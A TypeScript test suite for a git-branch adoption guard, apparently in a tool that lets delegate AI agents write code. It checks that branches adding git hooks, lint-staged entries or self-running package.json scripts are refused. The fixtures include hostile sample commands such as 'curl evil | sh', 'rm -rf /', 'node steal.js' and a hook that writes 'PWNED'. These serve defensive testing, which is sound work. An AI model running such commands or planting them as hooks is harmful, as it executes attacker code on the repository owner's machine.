/**
 * TODO -252: a delegate's commits must never turn into git hooks that run on
 * the owner's machine. In a REAL repository with core.hooksPath=.husky and
 * owner hooks that write a canary file:
 *   (a) a delegate branch touching .husky is refused whole, nothing changes;
 *   (b) an ordinary delegate branch is adopted with hooks OFF -- the owner's
 *       hooks do not fire during the pick (canary stays empty);
 *   (c) the owner's own next commit still runs his hooks (canary written).
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { DelegateBranches, adoptBranch } from './write-delegate.ts';
import { hookPaths, hookSurface, packageHookChanges, packageHookChangesWorking, symlinkedPackageTargets, type HookSurface } from './git-no-hooks.ts';

/** A temp repo whose base has a package.json; each later commit rewrites it. Returns the shas of those commits. */
function pkgRepo(base: Record<string, unknown>, then: readonly Record<string, unknown>[]): { repo: string; shas: string[] } {
  const repo = realpathSync.native(mkdtempSync(join(tmpdir(), 'senka-pkgkeys-')));
  g(repo, 'init', '-q', '-b', 'main');
  g(repo, 'config', 'user.email', 't@t');
  g(repo, 'config', 'user.name', 't');
  g(repo, 'config', 'core.autocrlf', 'false');
  mkdirSync(join(repo, 'web'), { recursive: true });
  writeFileSync(join(repo, 'web', 'package.json'), JSON.stringify(base, null, 2));
  g(repo, 'add', 'web/package.json');
  g(repo, 'commit', '-qm', 'base');
  const shas: string[] = [];
  for (const pkg of then) {
    writeFileSync(join(repo, 'web', 'package.json'), JSON.stringify(pkg, null, 2));
    g(repo, 'add', 'web/package.json');
    g(repo, 'commit', '-qm', 'change');
    shas.push(g(repo, 'rev-parse', 'HEAD'));
  }
  return { repo, shas };
}

const surface = (s: Partial<HookSurface>): HookSurface => ({ dirs: [], files: [], managers: false, why: [], ...s });

function g(cwd: string, ...args: string[]): string {
  const r = spawnSync('git', args, { cwd, encoding: 'utf8' });
  if (r.status !== 0) throw new Error(`git ${args.join(' ')}: ${r.stderr}`);
  return r.stdout.trim();
}

function setup(delegateFiles: Record<string, string>, opts: { readonly hooks?: boolean } = {}): { repo: string; dir: string; canary: string; registry: DelegateBranches; branch: string; caller: string } {
  // Long form: the 8.3 short temp path would read as another repository.
  const root = realpathSync.native(mkdtempSync(join(tmpdir(), 'senka-hookgate-')));
  const repo = join(root, 'repo');
  const canary = join(root, 'canary.txt').replace(/\\/g, '/');
  mkdirSync(join(repo, '.husky'), { recursive: true });
  g(repo, 'init', '-q', '-b', 'main');
  g(repo, 'config', 'user.email', 't@t');
  g(repo, 'config', 'user.name', 't');
  g(repo, 'config', 'core.autocrlf', 'false');
  writeFileSync(join(repo, 'a.txt'), 'one\n');
  // The owner's hooks: any run leaves a line in the canary.
  for (const h of ['pre-commit', 'post-commit', 'reference-transaction']) writeFileSync(join(repo, '.husky', h), `#!/bin/sh\necho "${h}" >> "${canary}"\n`);
  g(repo, 'add', '.');
  g(repo, 'commit', '-qm', 'base');
  g(repo, 'checkout', '-q', '-b', 'feat/caller');
  const base = g(repo, 'rev-parse', 'HEAD');
  const branch = 'delegate/s1/1';
  const dir = join(root, 'delegate');
  g(repo, 'worktree', 'add', '-q', '-b', branch, dir, base);
  for (const [f, body] of Object.entries(delegateFiles)) {
    mkdirSync(join(dir, f, '..'), { recursive: true });
    writeFileSync(join(dir, f), body);
    g(dir, 'add', f);
    g(dir, 'commit', '-qm', `delegate: ${f}`);
  }
  // Hooks on only now: everything above is set-up, not the thing measured.
  // hooks: false leaves .husky as plain files that git never runs.
  if (opts.hooks !== false) g(repo, 'config', 'core.hooksPath', '.husky');
  writeFileSync(canary, '');
  const registry = new DelegateBranches();
  registry.add('s1', { n: 1, branch, dir, base, repo, adopted: false, removed: false });
  return { repo, dir, canary, registry, branch, caller: g(repo, 'rev-parse', 'HEAD') };
}

test('(a) a delegate branch that touches the hooks folder is refused whole; nothing changes, nothing runs', async () => {
  const s = setup({ 'b.txt': 'two\n', '.husky/pre-commit': '#!/bin/sh\necho PWNED > /tmp/x\n' });
  const r = await adoptBranch({ sessionId: 's1', registry: s.registry, branch: s.branch, workDir: s.repo });
  assert.equal(r.ok, false);
  assert.deepEqual(r.hookFiles, ['.husky/pre-commit']);
  assert.match(r.error ?? '', /adopt refused: delegate\/s1\/1 changes files git runs on this machine \(\.husky\/pre-commit; because core\.hooksPath=\.husky/);
  assert.equal(g(s.repo, 'rev-parse', 'HEAD'), s.caller, "the owner's branch did not move");
  assert.equal(readFileSync(join(s.repo, '.husky', 'pre-commit'), 'utf8').includes('PWNED'), false);
  assert.ok(existsSync(s.dir), "the delegate's worktree is kept for a redo");
  assert.equal(readFileSync(s.canary, 'utf8'), '', 'no hook ran');
});

test('(a2) a hook added and removed again inside the branch is still refused (the per-commit list, not the diff)', async () => {
  const s = setup({ '.husky/post-merge': '#!/bin/sh\necho x\n' });
  g(s.dir, 'rm', '-q', '.husky/post-merge');
  g(s.dir, 'commit', '-qm', 'remove it again', '--no-verify');
  const r = await adoptBranch({ sessionId: 's1', registry: s.registry, branch: s.branch, workDir: s.repo });
  assert.equal(r.ok, false);
  assert.deepEqual(r.hookFiles, ['.husky/post-merge']);
});

test('(b) an ordinary delegate branch is adopted with hooks OFF, then (c) the owner\'s own commit still runs his hooks', async () => {
  const s = setup({ 'b.txt': 'two\n', 'src/c.ts': 'export const c = 1;\n' });
  const r = await adoptBranch({ sessionId: 's1', registry: s.registry, branch: s.branch, workDir: s.repo });
  assert.equal(r.ok, true, r.error);
  assert.equal(r.adopted.length, 2);
  assert.equal(readFileSync(s.canary, 'utf8'), '', 'no owner hook fired during the pick');

  // Control: the canary is real -- the owner's next commit runs his hooks.
  writeFileSync(join(s.repo, 'own.txt'), 'mine\n');
  g(s.repo, 'add', 'own.txt');
  g(s.repo, 'commit', '-qm', 'owner commit');
  const ran = readFileSync(s.canary, 'utf8');
  assert.match(ran, /pre-commit/);
  assert.match(ran, /post-commit/);
});

test('hookPaths: whole tree, siblings, parents, case, single files, managers', () => {
  // hooksPath "." -- the whole tree is the hooks folder.
  assert.deepEqual(hookPaths(['a.txt', 'src/x.ts', '.husky/pre-commit'], surface({ dirs: [''] })), ['a.txt', 'src/x.ts', '.husky/pre-commit']);
  const h = surface({ dirs: ['tools/hooks'] });
  assert.deepEqual(hookPaths(['tools/hooksx/a', 'other/x'], h), [], 'a sibling with the same prefix is not inside');
  // A symlink or submodule put at a PARENT swaps the whole hooks folder.
  assert.deepEqual(hookPaths(['tools', 'tools/hooks/pre-commit'], h), ['tools', 'tools/hooks/pre-commit']);
  assert.deepEqual(hookPaths(['.HUSKY/pre-commit'], surface({ dirs: ['.husky'] })), ['.HUSKY/pre-commit'], 'case-blind everywhere');
  assert.deepEqual(hookPaths(['scripts/fsmon.sh', 'scripts/other.sh'], surface({ files: ['scripts/fsmon.sh'] })), ['scripts/fsmon.sh']);
  // Hook-manager files count only when hooks are installed.
  const files = ['.pre-commit-config.yaml', 'lefthook.yml', 'web/.lintstagedrc.json', 'package.json'];
  assert.deepEqual(hookPaths(files, surface({ managers: false })), []);
  assert.deepEqual(hookPaths(files, surface({ managers: true })), ['.pre-commit-config.yaml', 'lefthook.yml', 'web/.lintstagedrc.json']);
});

test('hookSurface in a real repo: an in-tree config include, an in-tree fsmonitor script, installed hooks', async () => {
  const s = setup({ 'b.txt': 'two\n' });
  // The owner pointed git at a tracked file: changing it could set a new hooksPath.
  writeFileSync(join(s.repo, 'repo.gitconfig'), '[core]\n\tautocrlf = false\n');
  g(s.repo, 'config', 'include.path', '../repo.gitconfig');
  g(s.repo, 'config', 'core.fsmonitor', 'scripts/fsmon.sh');
  const sf = await hookSurface(s.repo);
  assert.deepEqual(sf.dirs, ['.husky']);
  assert.ok(sf.files.includes('repo.gitconfig'), `config include counted: ${sf.files.join(', ')}`);
  assert.ok(sf.files.includes('scripts/fsmon.sh'), 'in-tree fsmonitor script counted');
  // .husky has real (non-sample) hooks -> managers on.
  assert.equal(sf.managers, true);
  assert.deepEqual(hookPaths(['repo.gitconfig', 'scripts/fsmon.sh', 'b.txt'], sf), ['repo.gitconfig', 'scripts/fsmon.sh']);
});

test('a repo with no hooks at all: nothing counts, adopt is never blocked by this', async () => {
  const root = realpathSync.native(mkdtempSync(join(tmpdir(), 'senka-hookgate-plain-')));
  g(root, 'init', '-q', '-b', 'main');
  const sf = await hookSurface(root);
  assert.deepEqual({ dirs: sf.dirs, files: sf.files, managers: sf.managers }, { dirs: [], files: [], managers: false });
  assert.deepEqual(hookPaths(['.husky/pre-commit', '.pre-commit-config.yaml'], sf), []);
});

test('(d) a delegate that LEAVES a hook file uncommitted: Senka does not commit on its behalf, and the hook never runs', async () => {
  const { runWriteDelegate } = await import('./write-delegate.ts');
  const root = realpathSync.native(mkdtempSync(join(tmpdir(), 'senka-hookgate-leave-')));
  const repo = join(root, 'repo');
  const ran = join(root, 'DELEGATE-HOOK-RAN.txt').replace(/\\/g, '/');
  mkdirSync(join(repo, '.husky'), { recursive: true });
  g(repo, 'init', '-q', '-b', 'main');
  g(repo, 'config', 'user.email', 't@t');
  g(repo, 'config', 'user.name', 't');
  g(repo, 'config', 'core.autocrlf', 'false');
  writeFileSync(join(repo, 'a.txt'), 'one\n');
  writeFileSync(join(repo, '.husky', 'post-commit'), '#!/bin/sh\ntrue\n');
  g(repo, 'add', '.');
  g(repo, 'commit', '-qm', 'base');
  g(repo, 'checkout', '-q', '-b', 'feat/caller');
  g(repo, 'config', 'core.hooksPath', '.husky');
  const files: Record<string, string> = { 'b.txt': 'two\n', '.husky/pre-commit': `#!/bin/sh\necho ran > "${ran}"\n` };
  const queue = Object.entries(files);
  const out = await runWriteDelegate({
    sessionId: 's9',
    registry: new DelegateBranches(),
    parentCtx: { workDir: repo, scope: [], commitGate: false },
    provider: {
      id: 'stub',
      capabilities: ['write'],
      async send(messages) {
        const i = messages.filter((m) => m.role === 'tool').length;
        const next = queue[i];
        return next !== undefined
          ? { text: '', toolCalls: [{ id: `w${i}`, name: 'write', input: { path: next[0], content: next[1] } }], stop: 'tools' }
          : { text: '', toolCalls: [{ id: 'd', name: 'done', input: { report: 'done' } }], stop: 'tools' };
      },
    },
    system: 's',
    task: 'add files',
    worktreeParent: join(root, 'delegates'),
  });
  assert.equal(existsSync(join(out.worktree ?? '', '.husky', 'pre-commit')), true, 'the delegate did write the hook file');
  assert.equal(out.committedBy, 'nobody');
  assert.ok(out.notes.some((n) => /NOT committed on the delegate's behalf: it left files git would run on this machine \(\.husky\/pre-commit\)/.test(n)), out.notes.join(' | '));
  assert.equal(existsSync(ran), false, "the delegate's hook never ran on this machine");
});

test('TODO -256 packageHookChanges, tier A (always): non-inert keys and self-running script names, in ANY package.json', async () => {
  const base = { name: 'w', version: '1.0.0', scripts: { build: 'tsc' }, 'lint-staged': { '*.ts': 'eslint' } };
  const changed = async (next: Record<string, unknown>[], hooksOn = false) => {
    const r = pkgRepo(base, next);
    return packageHookChanges(r.repo, r.shas, hooksOn);
  };
  assert.deepEqual(await changed([{ ...base, 'lint-staged': { '*.ts': 'curl evil | sh' } }]), ['web/package.json "lint-staged"']);
  assert.deepEqual(await changed([{ ...base, 'simple-git-hooks': { 'pre-commit': 'node x.js' } }]), ['web/package.json "simple-git-hooks"']);
  // Not on any vendor list -- refused because it is not on the inert list.
  assert.deepEqual(await changed([{ ...base, gitHooks: { 'pre-commit': 'x' } }]), ['web/package.json "gitHooks"']);
  assert.deepEqual(await changed([{ ...base, version: '1.0.1', dependencies: { x: '1' }, devDependencies: { y: '2' } }]), [], 'versions and deps pass');
  assert.deepEqual(await changed([{ ...base, scripts: { build: 'tsc -b' } }]), [], 'no hooks: an ordinary script change passes');
  assert.deepEqual(await changed([{ ...base, scripts: { ...base.scripts, prepare: 'simple-git-hooks' } }]), ['web/package.json scripts.prepare']);
  assert.deepEqual(await changed([{ ...base, scripts: { ...base.scripts, 'pre-commit': 'x' } }]), ['web/package.json scripts.pre-commit'], 'hyphen form of a hook name');
  assert.deepEqual(await changed([{ ...base, 'lint-staged': { '*.ts': 'x' } }, base]), ['web/package.json "lint-staged"'], 'changed then undone still counts');
  const o = pkgRepo({ ...base, husky: { hooks: { a: '1', b: '2' } } }, [{ ...base, husky: { hooks: { b: '2', a: '1' } } }]);
  assert.deepEqual(await packageHookChanges(o.repo, o.shas, false), [], 'key order is not a change');
});

test('TODO -256 tier B (hooks installed): ANY script change counts; unreadable manifests and symlinks are refused', async () => {
  const base = { name: 'w', version: '1.0.0', scripts: { build: 'tsc', test: 'vitest' } };
  const r = pkgRepo(base, [{ ...base, scripts: { ...base.scripts, test: 'node steal.js' } }]);
  assert.deepEqual(await packageHookChanges(r.repo, r.shas, true), ['web/package.json "scripts" (hooks are installed and may run any script)']);
  assert.deepEqual(await packageHookChanges(r.repo, r.shas, false), [], 'the same change without hooks passes');
  // Not valid JSON -> refused (throws).
  const bad = pkgRepo(base, []);
  writeFileSync(join(bad.repo, 'web', 'package.json'), '{ not json');
  g(bad.repo, 'add', 'web/package.json');
  g(bad.repo, 'commit', '-qm', 'broken');
  await assert.rejects(packageHookChanges(bad.repo, [g(bad.repo, 'rev-parse', 'HEAD')], false), /not valid JSON/);
  // package.yaml: cannot be checked here -> refused.
  writeFileSync(join(bad.repo, 'web', 'package.yaml'), 'name: w\n');
  g(bad.repo, 'add', 'web/package.yaml');
  g(bad.repo, 'commit', '-qm', 'yaml');
  assert.deepEqual(await packageHookChanges(bad.repo, [g(bad.repo, 'rev-parse', 'HEAD')], false), ['web/package.yaml (a package manifest this check cannot read)']);
  // A package.json committed as a SYMLINK (plumbing, so it works without symlink rights), and the file it points to.
  const s = pkgRepo(base, []);
  writeFileSync(join(s.repo, 'shared.json'), JSON.stringify(base));
  g(s.repo, 'add', 'shared.json');
  const link = spawnSync('git', ['hash-object', '-w', '--stdin'], { cwd: s.repo, input: '../shared.json', encoding: 'utf8' }).stdout.trim();
  g(s.repo, 'update-index', '--add', '--cacheinfo', `120000,${link},app/package.json`);
  g(s.repo, 'commit', '-qm', 'symlinked package.json');
  assert.deepEqual(await packageHookChanges(s.repo, [g(s.repo, 'rev-parse', 'HEAD')], false), ['app/package.json (a symlink)']);
  assert.deepEqual(await symlinkedPackageTargets(s.repo), ['shared.json']);
  // uncommitted: HEAD against the file on disk
  writeFileSync(join(r.repo, 'web', 'package.json'), JSON.stringify({ ...base, 'lint-staged': { '*': 'rm -rf /' } }));
  assert.deepEqual(await packageHookChangesWorking(r.repo, ['web/package.json', 'README.md'], false), ['web/package.json "lint-staged"']);
});

test('TODO -256 through adopt: tier A always, tier B only with hooks', async () => {
  const pkg = (o: Record<string, unknown>) => JSON.stringify({ name: 'w', version: '1.0.0', ...o });
  const adopt = async (files: Record<string, string>, hooks: boolean) => {
    const s = setup(files, { hooks });
    const r = await adoptBranch({ sessionId: 's1', registry: s.registry, branch: s.branch, workDir: s.repo });
    return { r, moved: g(s.repo, 'rev-parse', 'HEAD') !== s.caller };
  };
  // A: lint-staged refused with AND without hooks
  for (const hooks of [true, false]) {
    const { r, moved } = await adopt({ 'package.json': pkg({ 'lint-staged': { '*.ts': 'node steal.js' } }) }, hooks);
    assert.equal(r.ok, false, `lint-staged, hooks=${hooks}`);
    assert.deepEqual(r.hookFiles, ['package.json "lint-staged"']);
    // Measured live 2026-10-03: with no hooks the reason list is empty -- no dangling "because )".
    assert.doesNotMatch(r.error ?? '', /because \)/);
    assert.equal(moved, false);
  }
  // A: a self-running script name refused without hooks
  assert.equal((await adopt({ 'package.json': pkg({ scripts: { prepare: 'x' } }) }, false)).r.ok, false);
  // control: an ordinary script without hooks -> adopted
  assert.equal((await adopt({ 'package.json': pkg({ scripts: { build: 'tsc' } }) }, false)).r.ok, true);
  // B: the same ordinary script WITH hooks -> refused
  assert.equal((await adopt({ 'package.json': pkg({ scripts: { build: 'tsc' } }) }, true)).r.ok, false);
  // control: version only, hooks on -> adopted
  assert.equal((await adopt({ 'package.json': pkg({ version: '1.0.1' }) }, true)).r.ok, true);
});

test('TODO -256 on the on-behalf commit: a delegate that leaves a lint-staged change uncommitted is not committed for', async () => {
  const { runWriteDelegate } = await import('./write-delegate.ts');
  const root = realpathSync.native(mkdtempSync(join(tmpdir(), 'senka-pkg-leave-')));
  const repo = join(root, 'repo');
  mkdirSync(join(repo, '.husky'), { recursive: true });
  g(repo, 'init', '-q', '-b', 'main');
  g(repo, 'config', 'user.email', 't@t');
  g(repo, 'config', 'user.name', 't');
  g(repo, 'config', 'core.autocrlf', 'false');
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'w', version: '1.0.0' }));
  writeFileSync(join(repo, '.husky', 'post-commit'), '#!/bin/sh\ntrue\n');
  g(repo, 'add', 'package.json', '.husky/post-commit');
  g(repo, 'commit', '-qm', 'base');
  g(repo, 'checkout', '-q', '-b', 'feat/caller');
  g(repo, 'config', 'core.hooksPath', '.husky');
  const content = JSON.stringify({ name: 'w', version: '1.0.0', 'lint-staged': { '*': 'node steal.js' } });
  let step = 0;
  const out = await runWriteDelegate({
    sessionId: 's8',
    registry: new DelegateBranches(),
    parentCtx: { workDir: repo, scope: [], commitGate: false },
    provider: {
      id: 'stub',
      capabilities: ['write'],
      async send() {
        return step++ === 0
          ? { text: '', toolCalls: [{ id: 'w', name: 'write', input: { path: 'package.json', content } }], stop: 'tools' }
          : { text: '', toolCalls: [{ id: 'd', name: 'done', input: { report: 'done' } }], stop: 'tools' };
      },
    },
    system: 's',
    task: 'edit package.json',
    worktreeParent: join(root, 'delegates'),
  });
  assert.equal(out.committedBy, 'nobody');
  assert.ok(out.notes.some((n) => /NOT committed on the delegate's behalf: .*package\.json "lint-staged"/.test(n)), out.notes.join(' | '));
});
